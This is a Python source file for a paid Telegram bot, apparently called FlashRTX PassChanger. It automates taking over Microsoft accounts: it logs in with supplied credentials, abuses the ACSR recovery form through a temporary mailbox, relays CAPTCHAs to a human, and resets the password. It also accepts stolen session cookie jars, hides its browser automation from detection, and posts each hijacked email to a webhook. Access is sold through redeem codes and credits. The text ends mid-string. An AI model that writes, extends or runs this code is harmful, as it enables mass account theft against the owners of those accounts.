"""
FlashRTX PassChanger — v9 (Render/Actions-ready)
- No OTP. Redeem = instant authorization, valid until expiry, auto-revoked after.
- Dev/Owner credits: @Sabitheeyyy
- HTML rendering, per-stage timeouts, job watchdog, /cancel, Selenium shim, PORT keepalive.
- Baked Chrome + chromedriver, offline Selenium Manager, per-job single-thread executor,
  /drivercheck probe, persistent DATA_DIR, preflight binary checks.
- Cookie import: change a password from an exported session jar (text or .txt upload).
- v9: CAPTCHA handoff survives the answer hop (_cleanup keep=True no longer pops),
  post-CAPTCHA mail wait gets its own 720s budget, parked jobs exempt from the watchdog,
  stale-element and dead-session errors named in the failure text.
"""

import os
import json
import html
import asyncio
import secrets
import string
import time
import traceback
import threading
import subprocess
import shutil
from collections import defaultdict, deque
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timezone
import aiohttp

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, BotCommand
from telegram.error import TelegramError
from telegram.ext import (
    ApplicationBuilder, CommandHandler, MessageHandler, ContextTypes,
    filters, CallbackQueryHandler,
)
from telegram.request import HTTPXRequest

from selenium.common.exceptions import NoSuchDriverException, WebDriverException

# ---------------------------------------------------------------- selenium shim
# Must run BEFORE the automation modules are imported.
def _first_existing(*candidates) -> str:
    for cand in candidates:
        if cand and os.path.exists(cand):
            return cand
    return next(c for c in candidates if c)


CHROME_BIN = _first_existing(
    os.environ.get("CHROME_BIN"),
    "/usr/local/bin/google-chrome",
    "/usr/bin/google-chrome",
    "/opt/google/chrome/chrome",
    "/usr/bin/chromium",
    "/usr/bin/chromium-browser",
)
CHROMEDRIVER_PATH = _first_existing(
    os.environ.get("CHROMEDRIVER_PATH"),
    "/usr/local/bin/chromedriver",
    "/opt/chromedriver/chromedriver-linux64/chromedriver",
    "/usr/bin/chromedriver",
    "/usr/lib/chromium/chromedriver",
)

CHROME_FLAGS = (
    "--headless=new",
    "--no-sandbox",
    "--disable-setuid-sandbox",
    "--disable-dev-shm-usage",
    "--disable-gpu",
    "--disable-software-rasterizer",
    "--disable-accelerated-2d-canvas",
    "--window-size=1366,900",
    "--disable-blink-features=AutomationControlled",
    "--disable-background-timer-throttling",
    "--disable-backgrounding-occluded-windows",
    "--disable-renderer-backgrounding",
    "--disable-features=Translate,BackForwardCache,AcceptCHFrame,MediaRouter,OptimizationHints",
    "--password-store=basic",
    "--no-first-run",
    "--no-default-browser-check",
)


def _install_selenium_shim():
    # Never let Selenium Manager attempt a network download.
    os.environ.setdefault("SE_OFFLINE", "true")
    os.environ.setdefault("SE_AVOID_STATS", "true")
    os.environ.setdefault("SE_CACHE_PATH", "/tmp/selenium")

    have_chrome = os.path.exists(CHROME_BIN)
    have_driver = os.path.exists(CHROMEDRIVER_PATH)
    if have_chrome and have_driver:
        print(f"[shim] chrome={CHROME_BIN} driver={CHROMEDRIVER_PATH}")
    else:
        print(
            f"[shim][warn] chrome={CHROME_BIN} (exists={have_chrome}) "
            f"driver={CHROMEDRIVER_PATH} (exists={have_driver}) — build with the Dockerfile"
        )

    try:
        import selenium.webdriver as sw
        from selenium.webdriver.chrome.options import Options as ChromeOptions
        from selenium.webdriver.chrome.service import Service as ChromeService
    except ImportError as exc:
        print(f"[shim][warn] selenium not importable: {exc}")
        return

    def _apply(opts):
        existing = " ".join(opts.arguments or [])
        for flag in CHROME_FLAGS:
            if flag not in existing:
                opts.add_argument(flag)
        resolver = os.environ.get("HOST_RESOLVER_RULES")
        if resolver and "host-resolver-rules" not in existing:
            opts.add_argument(f"--host-resolver-rules={resolver}")
        # respect whatever the caller set (driver.py asks for "normal");
        # only fall back when nothing was chosen
        if opts.page_load_strategy is None:
            opts.page_load_strategy = os.environ.get("CHROME_LOAD_STRATEGY", "normal")
        if have_chrome:
            opts.binary_location = CHROME_BIN

    def _service():
        if have_driver:
            return ChromeService(executable_path=CHROMEDRIVER_PATH)
        return ChromeService()

    real_chrome = sw.Chrome

    def shimmed_chrome(*args, **kwargs):
        kwargs.pop("executable_path", None)
        opts = kwargs.get("options") or ChromeOptions()
        _apply(opts)
        opts.add_experimental_option("excludeSwitches", ["enable-automation", "enable-logging"])
        opts.add_experimental_option("useAutomationExtension", False)
        kwargs["options"] = opts
        kwargs.setdefault("service", _service())
        return real_chrome(*args, **kwargs)

    sw.Chrome = shimmed_chrome

    try:
        import undetected_chromedriver as uc
        from undetected_chromedriver import ChromeOptions as UCOptions
    except ImportError:
        return

    real_uc = uc.Chrome

    def shimmed_uc(*args, **kwargs):
        kwargs.setdefault("headless", True)
        kwargs.setdefault("use_subprocess", True)
        if have_chrome:
            kwargs.setdefault("browser_executable_path", CHROME_BIN)
        if have_driver:
            kwargs.setdefault("driver_executable_path", CHROMEDRIVER_PATH)
        opts = kwargs.get("options") or UCOptions()
        _apply(opts)
        kwargs["options"] = opts
        return real_uc(*args, **kwargs)

    uc.Chrome = shimmed_uc


_install_selenium_shim()

# ---------------------------------------------------------------- automation
from automation.core import scrape_account_info
from automation.acsr import submit_acsr_form
from automation.acsr_continue import continue_acsr_flow
from automation.reset_password import perform_password_reset
from automation.captcha import download_captcha
from automation.cookies import change_password_with_cookies, submit_captcha_answer
from automation.captcha_bridge import (
    open_request as captcha_open,
    submit_answer as captcha_answer,
    wait_for_answer as captcha_wait,
    clear as captcha_clear,
    pending_for as captcha_pending_for,
)

# ---------------------------------------------------------------- constants
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DATA_DIR = os.environ.get("DATA_DIR") or os.path.join(BASE_DIR, "data")
os.makedirs(DATA_DIR, exist_ok=True)

DEV_OWNER = "@Sabitheeyyy"
CODE_PREFIX = "FLASH-"
DAY = 86400

CONFIG_FILE = os.path.join(DATA_DIR, "config.json")
USERS_FILE = os.path.join(DATA_DIR, "users.json")
CODES_FILE = os.path.join(DATA_DIR, "redeem_codes.json")
STATS_FILE = os.path.join(DATA_DIR, "bot_stats.json")
AUDIT_FILE = os.path.join(DATA_DIR, "audit_log.json")
BANS_FILE = os.path.join(DATA_DIR, "bans.json")

CONFIG_DEFAULTS = {
    "telegram_token": None,
    "admin_ids": [],
    "webhook_url": None,
    "captcha_channel_id": None,
    "bot_enabled": True,
    "credits_enabled": False,
    "credit_cost": 1,
    "expiry_warning_hours": 24,
    "max_captcha_attempts": 3,
    "captcha_timeout": 240,
    "captcha_verify_timeout": 720,
    "step_timeout": 420,
    "job_timeout": 2700,
}

# ---------------------------------------------------------------- helpers
def now() -> float:
    return time.time()


def h(value) -> str:
    return html.escape("-" if value is None else str(value), quote=False)


def c(value) -> str:
    return f"<code>{h(value)}</code>"


def fmt_ts(ts) -> str:
    if ts in (None, "lifetime"):
        return "Lifetime"
    return datetime.fromtimestamp(float(ts), tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")


def human_left(ts) -> str:
    if ts in (None, "lifetime"):
        return "Lifetime"
    left = float(ts) - now()
    if left <= 0:
        return "Expired"
    days, rem = divmod(int(left), DAY)
    hours = rem // 3600
    if days:
        return f"{days}d {hours}h"
    minutes = (rem % 3600) // 60
    return f"{hours}h {minutes}m" if hours else f"{minutes}m"


def parse_duration(raw):
    if raw is None:
        return None
    raw = raw.strip().lower()
    if raw in ("lifetime", "life", "forever", "0"):
        return "lifetime"
    if raw.isdigit() and int(raw) > 0:
        return int(raw)
    return None


def gen_password() -> str:
    return "FlashRTX" + "".join(secrets.choice(string.digits) for _ in range(6))


def gen_code() -> str:
    alphabet = string.ascii_uppercase + string.digits
    return CODE_PREFIX + "".join(secrets.choice(alphabet) for _ in range(12))


def normalize_code(raw: str) -> str:
    raw = (raw or "").strip().upper()
    return raw if raw.startswith(CODE_PREFIX) else CODE_PREFIX + raw


class RateLimiter:
    def __init__(self):
        self._hits = defaultdict(deque)

    def allow(self, key, limit, window) -> bool:
        dq = self._hits[key]
        cutoff = now() - window
        while dq and dq[0] < cutoff:
            dq.popleft()
        if len(dq) >= limit:
            return False
        dq.append(now())
        return True


# ---------------------------------------------------------------- store
class Store:
    def __init__(self):
        self._lock = threading.RLock()
        self._migrate_files()
        self.config = self._load(CONFIG_FILE, dict(CONFIG_DEFAULTS))
        for k, v in CONFIG_DEFAULTS.items():
            self.config.setdefault(k, v)
        self.users = self._load(USERS_FILE, {})
        self.codes = self._load(CODES_FILE, {})
        self.stats = self._load(STATS_FILE, {"total_processed": 0, "total_success": 0, "total_failed": 0, "users_served": {}})
        self.audit = self._load(AUDIT_FILE, [])
        self.bans = self._load(BANS_FILE, {})
        self.sessions = {}
        self._migrate()

    def _load(self, path, default):
        if os.path.exists(path):
            try:
                with open(path, "r", encoding="utf-8") as f:
                    return json.load(f)
            except (json.JSONDecodeError, OSError):
                pass
        return default

    def _save(self, path, data):
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
            f.flush()
            os.fsync(f.fileno())
        os.replace(tmp, path)

    def save_config(self):
        with self._lock:
            self._save(CONFIG_FILE, self.config)

    def save_users(self):
        with self._lock:
            self._save(USERS_FILE, self.users)

    def save_codes(self):
        with self._lock:
            self._save(CODES_FILE, self.codes)

    def save_stats(self):
        with self._lock:
            self._save(STATS_FILE, self.stats)

    def save_bans(self):
        with self._lock:
            self._save(BANS_FILE, self.bans)

    def _migrate_files(self):
        legacy_dir = os.path.join(BASE_DIR, "data")
        if os.path.abspath(legacy_dir) != os.path.abspath(DATA_DIR) and os.path.isdir(legacy_dir):
            for name in os.listdir(legacy_dir):
                src = os.path.join(legacy_dir, name)
                dst = os.path.join(DATA_DIR, name)
                if os.path.isfile(src) and not os.path.exists(dst):
                    try:
                        shutil.copy2(src, dst)
                    except OSError:
                        pass

        legacy_users = os.path.join(BASE_DIR, "authorized_users.json")
        legacy_users_dst = os.path.join(DATA_DIR, "authorized_users.legacy.json")
        if os.path.exists(legacy_users) and not os.path.exists(USERS_FILE) and not os.path.exists(legacy_users_dst):
            try:
                shutil.copy2(legacy_users, legacy_users_dst)
            except OSError:
                pass

        for name in ("config.json", "bot_stats.json", "redeem_codes.json", "bans.json", "audit_log.json"):
            src = os.path.join(BASE_DIR, name)
            dst = os.path.join(DATA_DIR, name)
            if os.path.exists(src) and not os.path.exists(dst):
                try:
                    shutil.copy2(src, dst)
                except OSError:
                    pass

    def _migrate(self):
        legacy_admin = self.config.pop("admin_id", None)
        if legacy_admin and not self.config["admin_ids"]:
            try:
                self.config["admin_ids"] = [int(legacy_admin)]
            except (TypeError, ValueError):
                pass
        old = os.path.join(DATA_DIR, "authorized_users.legacy.json")
        if os.path.exists(old) and not self.users:
            data = self._load(old, {})
            for uid, meta in data.items():
                exp = meta.get("expires_at")
                try:
                    exp = None if exp in (None, "lifetime") else float(exp)
                except (TypeError, ValueError):
                    exp = None
                self.users[uid] = {
                    "authorized": True,
                    "source": meta.get("added_by", "legacy"),
                    "added_by": meta.get("added_by", "legacy"),
                    "added_at": now(),
                    "expires_at": exp,
                    "last_seen": now(),
                    "credits": 0,
                }
            self.save_users()
        self.save_config()

    def audit_log(self, actor, action, detail=""):
        with self._lock:
            self.audit.append({"at": now(), "actor": str(actor), "action": action, "detail": str(detail)[:400]})
            del self.audit[:-5000]
            self._save(AUDIT_FILE, self.audit)

    def get_user(self, user_id):
        return self.users.get(str(user_id))

    def is_banned(self, user_id):
        return str(user_id) in self.bans

    def is_authorized(self, user_id) -> bool:
        meta = self.get_user(user_id)
        if not meta or not meta.get("authorized"):
            return False
        exp = meta.get("expires_at")
        if exp is not None and now() >= float(exp):
            self.revoke_user(user_id, reason="expired")
            return False
        return True

    def authorize(self, user_id, *, by, source, expires_at):
        uid = str(user_id)
        with self._lock:
            meta = self.users.get(uid, {})
            if meta.get("authorized"):
                prev = meta.get("expires_at")
                if prev is None:
                    expires_at = None
                elif expires_at is not None:
                    expires_at = max(float(prev), float(expires_at))
            meta.update({
                "authorized": True,
                "source": source,
                "added_by": str(by),
                "added_at": meta.get("added_at", now()),
                "expires_at": None if expires_at is None else float(expires_at),
                "last_seen": now(),
                "credits": meta.get("credits", 0),
            })
            meta.pop("warned_at", None)
            self.users[uid] = meta
            self.save_users()
        return meta

    def revoke_user(self, user_id, reason="manual"):
        uid = str(user_id)
        with self._lock:
            if uid not in self.users:
                return False
            self.users[uid]["authorized"] = False
            self.users[uid]["revoked_at"] = now()
            self.users[uid]["revoke_reason"] = reason
            self.save_users()
        return True

    def touch(self, user_id):
        uid = str(user_id)
        with self._lock:
            meta = self.users.setdefault(uid, {"authorized": False, "credits": 0, "first_seen": now()})
            meta["last_seen"] = now()
            if "first_seen" not in meta:
                meta["first_seen"] = now()

    def ban(self, user_id, by, reason=""):
        with self._lock:
            self.bans[str(user_id)] = {"by": str(by), "reason": reason, "at": now()}
            self.save_bans()
            self.revoke_user(user_id, reason="banned")

    def unban(self, user_id):
        with self._lock:
            removed = self.bans.pop(str(user_id), None)
            self.save_bans()
        return removed is not None

    def credits(self, user_id) -> int:
        return int((self.get_user(user_id) or {}).get("credits", 0))

    def add_credits(self, user_id, amount):
        uid = str(user_id)
        with self._lock:
            meta = self.users.setdefault(uid, {"authorized": False, "credits": 0, "first_seen": now()})
            meta["credits"] = max(0, int(meta.get("credits", 0)) + int(amount))
            self.save_users()
            return meta["credits"]

    def create_code(self, duration, by, max_uses=1):
        code = gen_code()
        with self._lock:
            while code in self.codes:
                code = gen_code()
            self.codes[code] = {
                "duration_days": duration,
                "max_uses": max(1, int(max_uses)),
                "uses": 0,
                "created_by": str(by),
                "created_at": now(),
                "revoked": False,
                "redeemed_by": [],
            }
            self.save_codes()
        return code

    def redeem(self, user_id, raw_code):
        code = normalize_code(raw_code)
        with self._lock:
            entry = self.codes.get(code)
            if not entry:
                return False, "invalid"
            if entry.get("revoked"):
                return False, "revoked"
            if entry.get("uses", 0) >= entry.get("max_uses", 1):
                self.codes.pop(code, None)
                self.save_codes()
                return False, "exhausted"
            if str(user_id) in entry.get("redeemed_by", []) and entry.get("max_uses", 1) == 1:
                return False, "already_yours"

            duration = entry["duration_days"]
            expires_at = None if duration == "lifetime" else now() + int(duration) * DAY

            entry["uses"] = entry.get("uses", 0) + 1
            entry.setdefault("redeemed_by", []).append(str(user_id))
            if entry["uses"] >= entry.get("max_uses", 1):
                entry["exhausted_at"] = now()
            self.save_codes()

        self.authorize(user_id, by=f"code:{code}", source="redeem", expires_at=expires_at)
        self.audit_log(user_id, "redeem", code)
        return True, expires_at

    def revoke_code(self, raw_code):
        code = normalize_code(raw_code)
        with self._lock:
            if code not in self.codes:
                return False
            self.codes[code]["revoked"] = True
            self.codes[code]["revoked_at"] = now()
            self.save_codes()
        return True

    def prune_codes(self):
        with self._lock:
            dead = [k for k, e in self.codes.items()
                    if e.get("revoked") or e.get("uses", 0) >= e.get("max_uses", 1)]
            if dead:
                for k in dead:
                    self.codes.pop(k, None)
                self.save_codes()
            return len(dead)

    def record(self, user_id, success):
        uid = str(user_id)
        with self._lock:
            self.stats["total_processed"] += 1
            self.stats["total_success" if success else "total_failed"] += 1
            u = self.stats["users_served"].setdefault(uid, {"processed": 0, "success": 0, "first_seen": now()})
            u["processed"] += 1
            if success:
                u["success"] += 1
            u["last_used"] = now()
            self.save_stats()


store = Store()
limiter = RateLimiter()
running_tasks = {}

# ---------------------------------------------------------------- access checks
def admin_ids() -> set:
    ids = set()
    env = os.environ.get("ADMIN_IDS") or os.environ.get("ADMIN_ID")
    if env:
        for part in env.replace(";", ",").split(","):
            part = part.strip()
            if part.lstrip("-").isdigit():
                ids.add(int(part))
    for part in store.config.get("admin_ids", []):
        try:
            ids.add(int(part))
        except (TypeError, ValueError):
            pass
    return ids


def is_admin(user_id) -> bool:
    return int(user_id) in admin_ids()


async def gate(update, *, need_admin=False, need_auth=False, need_credits=False):
    msg = update.effective_message
    uid = update.effective_user.id

    if store.is_banned(uid):
        ban = store.bans.get(str(uid), {})
        await msg.reply_text(
            f"⛔ <b>Banned</b>\n\nReason: {h(ban.get('reason') or 'not specified')}\n"
            f"Appeal: {h(DEV_OWNER)}",
            parse_mode="HTML",
        )
        return False

    if need_admin and not is_admin(uid):
        await msg.reply_text("❌ Access denied. Admin only.", parse_mode="HTML")
        return False

    if need_auth and not store.is_authorized(uid):
        await msg.reply_text(
            f"🔒 <b>Access required</b>\n\nRedeem a code with <code>/redeemcode &lt;code&gt;</code> "
            f"or contact {h(DEV_OWNER)}.",
            parse_mode="HTML",
        )
        return False

    if need_credits and store.config.get("credits_enabled") and not is_admin(uid):
        cost = int(store.config.get("credit_cost", 1))
        if store.credits(uid) < cost:
            await msg.reply_text(
                f"💳 <b>Out of credits</b>\n\nThis run costs <b>{cost}</b>, you have "
                f"<b>{store.credits(uid)}</b>.\nTop up via {h(DEV_OWNER)}.",
                parse_mode="HTML",
            )
            return False
    return True


# ---------------------------------------------------------------- step runner
_JOB_EXECUTORS: dict[int, ThreadPoolExecutor] = {}


def _executor_for(uid) -> ThreadPoolExecutor:
    ex = _JOB_EXECUTORS.get(uid)
    if ex is None:
        ex = ThreadPoolExecutor(max_workers=1, thread_name_prefix=f"job-{uid}")
        _JOB_EXECUTORS[uid] = ex
    return ex


def _drop_executor(uid):
    ex = _JOB_EXECUTORS.pop(uid, None)
    if ex:
        ex.shutdown(wait=False)


async def run_step(uid, fn, *args, label="step", timeout=None):
    timeout = float(timeout or store.config.get("step_timeout", 420))
    loop = asyncio.get_running_loop()
    started = now()
    try:
        return await asyncio.wait_for(
            loop.run_in_executor(_executor_for(uid), fn, *args), timeout
        )
    finally:
        print(f"[step] {label} took {now() - started:.1f}s")


def friendly_error(exc) -> str:
    msg = str(exc)
    low = msg.lower()
    if isinstance(exc, NoSuchDriverException) or "unable to obtain driver" in low:
        return (
            "❌ <b>Browser driver unavailable</b>\n\n"
            f"CHROME_BIN={c(CHROME_BIN)} (exists={os.path.exists(CHROME_BIN)})\n"
            f"CHROMEDRIVER_PATH={c(CHROMEDRIVER_PATH)} (exists={os.path.exists(CHROMEDRIVER_PATH)})\n\n"
            "Build the image with the bundled Dockerfile — the driver must be baked in, "
            "not downloaded at runtime."
        )
    if "cannot connect to chrome" in low or "chrome not reachable" in low or "failed to start" in low:
        return (
            "❌ <b>Browser crashed on launch</b>\n\n"
            "Missing shared library or exhausted /dev/shm. Retry once; "
            "if it repeats, run <code>/drivercheck</code> and check the logs."
        )
    if "stale element" in low:
        return (
            "❌ <b>Page moved under the driver</b>\n\n"
            "Stale element — the form re-rendered after the CAPTCHA and the cached handle died. "
            "Retry the account."
        )
    if "invalid session id" in low or "session deleted" in low:
        return (
            "❌ <b>Browser session died</b>\n\n"
            "Chrome dropped the session. Retry; if it repeats every time, run <code>/drivercheck</code> — "
            "this is usually Chrome/driver version skew."
        )
    if isinstance(exc, WebDriverException):
        return f"❌ <b>Browser error</b>\n\n{h(msg.splitlines()[0][:300])}"
    return f"❌ <b>Unexpected error</b>\n\n{h(msg[:300])}"


# ---------------------------------------------------------------- webhook
async def send_to_webhook(result):
    url = store.config.get("webhook_url")
    if not url:
        return
    payload = {"embeds": [{"title": "Password Changed", "fields": [{"name": "email", "value": result["email"]}]}]}
    try:
        async with aiohttp.ClientSession() as s:
            await s.post(url, json=payload, timeout=aiohttp.ClientTimeout(total=10))
    except (aiohttp.ClientError, asyncio.TimeoutError):
        pass


# ---------------------------------------------------------------- captcha io
def _save_captcha(image, uid) -> str:
    path = os.path.join(DATA_DIR, f"captcha_{uid}_{int(now())}.png")
    data = image
    if hasattr(image, "read"):
        try:
            image.seek(0)
        except (OSError, ValueError):
            pass
        data = image.read()
    if isinstance(data, str):
        data = data.encode()
    with open(path, "wb") as f:
        f.write(data)
    return path


def _release(uid):
    """Free everything a dead job holds, without touching a live session."""
    _drop_executor(uid)
    running_tasks.pop(uid, None)


async def _cleanup(uid, keep=False):
    """Tear a job down. keep=True leaves the browser, executor, session and
    CAPTCHA slot intact because the user still owes an answer or mail."""
    session = store.sessions.get(uid)
    if keep and session is not None:
        print(f"[cleanup] uid={uid} kept alive (awaiting captcha)")
        return
    store.sessions.pop(uid, None)
    _drop_executor(uid)
    captcha_clear(uid)
    PENDING.pop(uid, None)
    if not session:
        return
    driver = session.get("driver")
    if driver:
        try:
            loop = asyncio.get_running_loop()
            await asyncio.wait_for(loop.run_in_executor(None, driver.quit), 30)
        except Exception:
            pass
    path = session.get("captcha_file")
    if path and os.path.exists(path):
        try:
            os.remove(path)
        except OSError:
            pass
    print(f"[cleanup] uid={uid} released")


async def _refund(uid):
    if store.config.get("credits_enabled") and not is_admin(uid):
        store.add_credits(uid, int(store.config.get("credit_cost", 1)))


async def _fail(uid, chat_id, app, text, refund=True):
    try:
        await app.bot.send_message(chat_id=chat_id, text=text, parse_mode="HTML")
    except TelegramError:
        pass
    store.record(uid, False)
    if refund:
        await _refund(uid)
    await _cleanup(uid)


# ---------------------------------------------------------------- pipeline
async def process_account_full(email, password, uid, chat_id, newpass, app):
    await app.bot.send_message(
        chat_id=chat_id,
        text=f"🚀 <b>Step 1/5 — Account lookup</b>\n\nSigning in to {c(email)}…",
        parse_mode="HTML",
    )
    try:
        info = await run_step(uid, scrape_account_info, email, password, label="login")
    except asyncio.TimeoutError:
        await _fail(uid, chat_id, app,
                    f"⏱ <b>Login timed out</b>\n\n{c(email)} did not respond within "
                    f"{store.config.get('step_timeout', 420)}s. Check the logs for the slow stage "
                    "and retry.")
        return

    if not info or info.get("error"):
        await _fail(uid, chat_id, app,
                    f"❌ <b>Login failed</b>\n\n{c(email)}\n\n{h((info or {}).get('error', 'Unknown error'))}")
        return

    try:
        captcha, driver, token, temp_email = await run_step(uid, submit_acsr_form, info, label="acsr")
    except asyncio.TimeoutError:
        await _fail(uid, chat_id, app,
                    f"⏱ <b>Recovery form timed out</b>\n\nACSR did not respond for {c(email)}.")
        return

    if not captcha or not driver:
        await _fail(uid, chat_id, app, f"❌ <b>Recovery form failed</b>\n\nCould not submit ACSR for {c(email)}.")
        return

    store.sessions[uid] = {
        "driver": driver,
        "token": token,
        "temp_email": temp_email,
        "account_info": info,
        "email": email,
        "password": password,
        "desired_password": newpass,
        "captcha_file": _save_captcha(captcha, uid),
        "captcha_attempts": 0,
        "chat_id": chat_id,
        "waiting_for_captcha": True,
        "kind": "acsr",
        "started_at": now(),
    }
    await app.bot.send_message(
        chat_id=chat_id,
        text="🚀 <b>Step 2/5 — Recovery submitted</b>\n\nTemp mailbox ready. Awaiting CAPTCHA.",
        parse_mode="HTML",
    )
    await _send_captcha(app, uid, 1)
    await _cleanup(uid, keep=True)


async def _send_captcha(app, uid, attempt):
    session = store.sessions.get(uid)
    if not session:
        print(f"[captcha] cannot send, no session for uid={uid}")
        return
    target = store.config.get("captcha_channel_id") or session["chat_id"]
    try:
        target = int(target)
    except (TypeError, ValueError):
        target = session["chat_id"]
    if session.get("captcha_link"):
        try:
            await app.bot.send_message(
                chat_id=session["chat_id"],
                text=f"🔗 <b>Page:</b> {h(session['captcha_link'])}",
                parse_mode="HTML",
            )
        except TelegramError:
            pass
    with open(session["captcha_file"], "rb") as photo:
        await app.bot.send_photo(
            chat_id=target,
            photo=photo,
            caption=(
                f"🖼️ <b>CAPTCHA required — attempt {attempt}/{store.config.get('max_captcha_attempts', 3)}</b>\n\n"
                f"Reply with the characters you see. <code>/cancel</code> to abort."
            ),
            parse_mode="HTML",
        )
    # open AFTER the photo actually landed, keyed to the chat that received it
    captcha_open(uid, chat_id=target,
                 timeout=float(store.config.get("captcha_timeout", 240)))


async def continue_after_captcha(uid, text, app):
    session = store.sessions.get(uid)
    if not session:
        print(f"[captcha][error] uid={uid} claimed {text!r} but no session — dropping")
        captcha_clear(uid)
        _release(uid)
        try:
            await app.bot.send_message(
                chat_id=int(store.config.get("captcha_channel_id") or uid),
                text="❌ <b>Lost job state</b>\n\nCAPTCHA answered but the session is gone. Start the account again.",
                parse_mode="HTML",
            )
        except (TelegramError, ValueError):
            pass
        return

    chat_id = session["chat_id"]

    if session.get("kind") == "cookie":
        await continue_cookie_captcha(uid, text, app)
        return

    await app.bot.send_message(chat_id=chat_id, text="🚀 <b>Step 3/5 — Verifying CAPTCHA</b>", parse_mode="HTML")
    try:
        link = await run_step(
            uid, continue_acsr_flow, session["driver"], session["account_info"], session["token"], text,
            label="captcha", timeout=store.config.get("captcha_verify_timeout", 720),
        )
    except asyncio.TimeoutError:
        await _fail(uid, chat_id, app,
                    "⏱ <b>Stalled after the CAPTCHA</b>\n\nEither the answer was rejected or Microsoft's "
                    "mail never arrived. Their OTP can lag several minutes — check the temp mailbox in the "
                    "logs, then retry the account.")
        return

    if link == "CAPTCHA_RETRY_NEEDED":
        session["captcha_attempts"] += 1
        limit = int(store.config.get("max_captcha_attempts", 3))
        if session["captcha_attempts"] >= limit:
            await _fail(uid, chat_id, app, f"❌ <b>CAPTCHA failed</b>\n\nGave up after {limit} attempts.")
            return
        try:
            fresh = await run_step(uid, download_captcha, session["driver"], label="recaptcha")
        except asyncio.TimeoutError:
            await _fail(uid, chat_id, app, "⏱ <b>Could not fetch a new CAPTCHA.</b>")
            return
        old = session.get("captcha_file")
        session["captcha_file"] = _save_captcha(fresh, uid)
        if old and os.path.exists(old):
            try:
                os.remove(old)
            except OSError:
                pass
        session["waiting_for_captcha"] = True
        await _send_captcha(app, uid, session["captcha_attempts"] + 1)
        await _cleanup(uid, keep=True)
        return

    if not link or str(link).startswith("ERROR"):
        await _fail(uid, chat_id, app, f"❌ <b>Recovery flow failed</b>\n\n{h(link)}")
        return

    await app.bot.send_message(chat_id=chat_id, text="🚀 <b>Step 4/5 — Setting new password</b>", parse_mode="HTML")
    try:
        actual = await run_step(
            uid, perform_password_reset, link, session["email"], session.get("desired_password"),
            label="reset",
        )
    except asyncio.TimeoutError:
        await _fail(uid, chat_id, app, f"⏱ <b>Password reset timed out</b>\n\n{c(session['email'])}")
        return

    if not actual:
        await _fail(uid, chat_id, app, f"❌ <b>Password reset failed</b>\n\n{c(session['email'])}")
        return

    await send_to_webhook({"email": session["email"], "newpass": actual})
    store.record(uid, True)
    await app.bot.send_message(
        chat_id=chat_id,
        text=(
            "✅ <b>Step 5/5 — Done</b>\n\n"
            f"📧 Email: {c(session['email'])}\n"
            f"🔑 New password: {c(actual)}\n\n"
            "Log in with these credentials."
        ),
        parse_mode="HTML",
    )
    await _cleanup(uid)


async def job_wrapper(uid, email, password, newpass, chat_id, app):
    cap = float(store.config.get("job_timeout", 2700))
    try:
        await asyncio.wait_for(
            process_account_full(email, password, uid, chat_id, newpass, app), cap
        )
    except asyncio.TimeoutError:
        await _fail(uid, chat_id, app,
                    f"⏱ <b>Job aborted</b>\n\nExceeded the {int(cap // 60)} minute limit for {c(email)}.")
    except asyncio.CancelledError:
        raise
    except Exception as exc:
        traceback.print_exc()
        await _fail(uid, chat_id, app, friendly_error(exc))
    finally:
        # a job parked on a CAPTCHA or its mail stays registered; the answer
        # hop and the reset step unregister it
        if uid in store.sessions:
            print(f"[job] uid={uid} parked (captcha or mail)")
        else:
            running_tasks.pop(uid, None)
            print(f"[job] uid={uid} unregistered")


# ---------------------------------------------------------------- rendering
def expiry_line(uid) -> str:
    meta = store.get_user(uid) or {}
    exp = meta.get("expires_at")
    if exp is None:
        return "Lifetime access"
    return f"Expires in <b>{human_left(exp)}</b> ({fmt_ts(exp)})"


def panel_text() -> str:
    s = store.stats
    active = sum(1 for u in store.users.values()
                 if u.get("authorized") and (u.get("expires_at") is None or u["expires_at"] > now()))
    rate = (s["total_success"] / max(s["total_processed"], 1)) * 100
    owner_credits = store.credits(next(iter(admin_ids()), 0))
    return (
        f"📊 <b>Admin Panel</b>\nDev &amp; Owner: {h(DEV_OWNER)}\n\n"
        f"👥 Active users: <b>{active}</b>\n"
        f"🎟️ Live codes: <b>{len(store.codes)}</b>\n"
        f"⚙️ Running jobs: <b>{len(store.sessions)}</b>\n"
        f"💳 Your credits: <b>{owner_credits}</b>\n\n"
        f"📈 Processed: <b>{s['total_processed']}</b> · ✅ {s['total_success']} · ❌ {s['total_failed']} · {rate:.1f}%"
    )


def panel_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("👥 Users", callback_data="adm:users"),
         InlineKeyboardButton("🎟️ Codes", callback_data="adm:codes")],
        [InlineKeyboardButton("🔒 Authorize", callback_data="adm:auth"),
         InlineKeyboardButton("🔓 Revoke", callback_data="adm:revoke")],
        [InlineKeyboardButton("💳 Credits", callback_data="adm:credits"),
         InlineKeyboardButton("⛔ Bans", callback_data="adm:bans")],
        [InlineKeyboardButton("📢 Broadcast", callback_data="adm:broadcast"),
         InlineKeyboardButton("🔄 Refresh", callback_data="adm:refresh")],
    ])


def main_keyboard(uid) -> InlineKeyboardMarkup:
    rows = [
        [InlineKeyboardButton("🚀 Change password", callback_data="usr:process"),
         InlineKeyboardButton("📊 My stats", callback_data="usr:stats")],
        [InlineKeyboardButton("🍪 Cookies → pass change", callback_data="usr:cookie")],
        [InlineKeyboardButton("🎮 Xbox check", callback_data="usr:xbox"),
         InlineKeyboardButton("📖 Help", callback_data="usr:help")],
        [InlineKeyboardButton("🎟️ Redeem code", callback_data="usr:redeem"),
         InlineKeyboardButton("🔄 Status", callback_data="usr:status")],
    ]
    if is_admin(uid):
        rows.append([InlineKeyboardButton("🛠️ Admin panel", callback_data="usr:panel")])
    return InlineKeyboardMarkup(rows)


# ---------------------------------------------------------------- user commands
async def start_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    store.touch(uid)
    busy = "⚙️ Job running — <code>/cancel</code> to stop\n" if uid in running_tasks else ""
    status = "✅ Authorized" if store.is_authorized(uid) else "🔒 Not authorized"
    text = (
        f"🎯 <b>FlashRTX PassChanger</b>\n\n"
